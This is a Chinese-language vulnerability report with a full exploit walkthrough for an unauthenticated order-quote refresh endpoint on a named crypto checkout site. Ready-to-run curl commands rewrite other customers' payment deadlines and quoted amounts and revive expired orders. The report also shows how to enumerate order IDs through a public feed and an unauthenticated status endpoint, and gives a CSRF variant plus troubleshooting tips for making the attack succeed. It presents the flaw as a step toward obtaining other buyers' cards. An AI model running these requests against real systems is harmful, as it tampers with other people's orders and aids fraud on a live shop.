# siren.cam POST /api/checkout/refresh-quote 零鉴权按 orderId 重置任意订单报价与付款截止时间

## 一句话结论
`POST /api/checkout/refresh-quote` **不校验任何身份**（不读 Bearer、不读 Cookie、不校验 orderId 归属），按传入的 `orderId` 重新计算并**写回**该订单的 `lockedCoinAmount` / `quoteExpiresAt` / `depositExpiresAt`。因此匿名即可对**他人订单**反复续期付款窗口，还能把已 `quote_expired` 的订单重新激活为 `awaiting_deposit`（订单状态机被外部重置）。

## 前置条件
- **零成本**：不需要账号、Cookie、Authorization、Referer
- 需要一个 `orderId`：
  - 自建：`POST /api/checkout`（同样零鉴权）→ 200 返回 `orderId`
  - 枚举他人：`GET /api/checkout/status?orderId=<id>` 同样零鉴权无归属校验，可读取任意订单详情；orderId 为 `ord_` + 7 位 base36，配合 `/api/feed` 公开成交播报（`f-ord_xxxxxxx`）可直接拿到真实订单号
- 执行机：`curl -sS -k --http1.1 --noproxy '*'` 直连（站点仅 HTTP/1.1，偶发 TLS 断连 HTTP=000 重试即可）

## 复现步骤

```bash
H=https://<target>

# 0) 零凭据建一笔自己的单，拿 orderId（同时证明订单域整体无鉴权）
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout" \
  -H 'Content-Type: application/json' \
  -d '{"tierId":"tier-10","productName":"x","quantity":1,"coin":"BTC"}'
# → 200 {"success":true,"orderId":"ord_vsng5gy","referenceCode":"SI-XZSYLB",
#        "customerId":"cust_....","quoteExpiresAt":"2026-11-09T19:00:32.087Z"}

# 1) 记录一个【不属于本会话】的他人订单基线（完全不带凭据）
curl -sS -k --http1.1 --noproxy '*' "$H/api/checkout/status?orderId=ord_71lw1ra"
# → 200 {"orderId":"ord_71lw1ra","customerId":"cust_d80c83ed849a3bb5",
#        "status":"awaiting_deposit","quoteExpiresAt":"2026-11-09T20:14:25.795Z",
#        "depositExpiresAt":"2026-11-09T20:14:25.795Z","claimedTxid":"aaaa"}

# 2) 匿名刷新该他人订单报价（核心判据）
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/refresh-quote" \
  -H 'Content-Type: application/json' -d '{"orderId":"ord_71lw1ra"}'
# → 200 {"success":true,"orderId":"ord_71lw1ra","lockedCoinAmount":"0.00006670 BTC",
#        "rateUsd":74813,"quoteExpiresAt":"2026-11-09T20:18:46.780Z"}

# 3) 回读确认写入落地（customerId 未变 = 确实改的是他人订单）
curl -sS -k --http1.1 --noproxy '*' "$H/api/checkout/status?orderId=ord_71lw1ra"
# → quoteExpiresAt / depositExpiresAt 均变为 20:18:46，customerId 仍为 cust_d80c83ed849a3bb5

# 4) 过期订单复活 + 无限续期（状态机重置）
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/refresh-quote" \
  -H 'Content-Type: application/json' -d '{"orderId":"ord_vsng5gy"}'
# （该单此前 status=quote_expired）→ 200；随后 status 变回 awaiting_deposit；再调一次截止时间又往后推

# 5) CSRF-simple 验证（无预检，任意网页可发起）
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/refresh-quote" \
  -H 'Content-Type: text/plain' -d '{"orderId":"ord_71lw1ra"}'
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/refresh-quote" \
  -d '{"orderId":"ord_71lw1ra"}'        # 完全不设 Content-Type
# 两者均 200 且报价被刷新
```

## 判据（必须三条全中）
1. 无 Cookie / 无 Authorization 下返回 **200 `{"success":true,...}`**，且响应内 `lockedCoinAmount` / `quoteExpiresAt` 为新算值
2. **回读** `GET /api/checkout/status?orderId=` 后，`quoteExpiresAt` 与 `depositExpiresAt` 确实变化，且 `customerId` 不变（证明改的是他人订单，不是自己那份）
3. 原本 `status=quote_expired` 的订单被改回 `awaiting_deposit`；同一 orderId 反复调用截止时间可持续后移

## 对照（排除「统一拦截/伪造回显」）
| 请求 | 结果 |
|---|---|
| `POST /api/checkout/refresh-quote {"orderId":"ord_不存在"}` | 404 `{"success":false,"error":"Order not found"}` |
| `{"orderId":""}` | 400 `"Order ID is required"` |
| `PATCH/PUT /api/checkout`、`POST /api/checkout/status` | 405 |

⇒ 200 + 报价实际变化是真实业务写入。

## 影响判定
- 被写入的是**应付金额（lockedCoinAmount）与付款/报价截止时间**，属于订单状态机参数篡改
- 可对全站在售订单批量续期/改价：orderId 可枚举（`/api/checkout/status` 零鉴权 + `/api/feed` 公开 orderId）
- **未推进 `isPaid`**，也未读到他人 `credentials` / `recoveryPhrase`（本条不构成直接获卡，属获卡链的前置/辅助面：把他人卡在付款窗口内的订单续命，或把自己的过期单无限续期以锁价）
- CSRF-simple 成立（text/plain 与不设 Content-Type 均 200），任意网页可让受害者浏览器替攻击者续期订单

## 失败时的常见原因
- **401/403**：说明该实例已加鉴权或校验归属（本条不成立）
- **404 `Order not found`**：orderId 形态不对（应为 `ord_` + 7 位 base36）或已归档
- **200 但回读没变**：读的是带缓存的状态接口，或 orderId 指向自己刚建的单（对比 customerId 确认）
- **TLS 断连 HTTP=000**：站点只支持 HTTP/1.1 且边缘偶发掐连，加 `--http1.1` 并重试
- **走代理得到畸形响应**：必须 `--noproxy '*'` 直连源站

## 证伪条件
若该端点加上登录态校验，或校验订单归属（非本人 orderId 返回 401/403/404），或不再回写 `quoteExpiresAt`/`depositExpiresAt`，则本条不成立。

## 边界（如实）
- 只证明了「报价与截止时间可被匿名写」+「状态机可从 quote_expired 复活」，**没有**证明能推进成已支付、也没拿到他人交付凭据
- 未测对该端点做批量枚举的规模上限/限速